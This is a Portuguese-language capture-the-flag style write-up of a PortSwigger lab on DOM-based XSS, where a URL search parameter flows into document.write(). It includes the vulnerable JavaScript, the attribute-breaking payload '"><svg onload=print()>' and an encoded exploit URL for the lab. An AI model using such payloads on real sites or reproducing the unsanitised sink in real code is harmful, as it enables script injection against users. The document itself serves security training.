# Lab 06 — DOM XSS via document.write com location.search

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink
**Categoria:** DOM-based

## Objetivo

Injetar XSS via parâmetro de busca que é passado diretamente para `document.write()`.

## Vulnerabilidade

A função de busca usa `document.write()` para inserir um elemento `<img>` na página, construindo o `src` com o termo de busca diretamente da URL sem sanitização:

```javascript
// Código vulnerável
function trackSearch(query) {
  document.write('<img src="/resources/images/tracker.gif?searchTerms=' + query + '">');
}

var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
  trackSearch(query);
}
```

**Payload:** Fechar atributo `src`, fechar tag `<img>` e injetar elemento SVG:

```
"><svg onload=print()>
```

## Passos para resolver

1. Procurar no código fonte o uso de `document.write` com dados do `location.search`
2. Identificar o contexto de inserção (dentro de atributo `src`)
3. Construir payload para escapar o contexto atual: `"><svg onload=print()>`
4. Confirmar execução de `print()` visitando a URL com o payload

## Exploit / Payload

```
https://SEU-LAB-ID.web-security-academy.net/?search=%22%3E%3Csvg%20onload%3Dprint()%3E
```

Que decodificado é:
```
?search="><svg onload=print()>
```

O HTML resultante no DOM:
```html
<img src="/resources/images/tracker.gif?searchTerms="><svg onload=print()>">
```

## Por que funciona

O parâmetro `search` da URL (source: `location.search`) é passado diretamente para `document.write()` (sink) sem qualquer sanitização ou encoding. O `document.write()` interpreta HTML bruto, então ao injetar `"` o atacante fecha o atributo `src` da tag `<img>`, depois `>` fecha a própria tag `<img>`, e `<svg onload=print()>` é uma nova tag SVG com um evento `onload` que executa `print()`. O navegador renderiza o SVG e dispara o evento assim que o elemento é carregado. A URL pode ser entregue diretamente à vítima ou via redirecionamento.
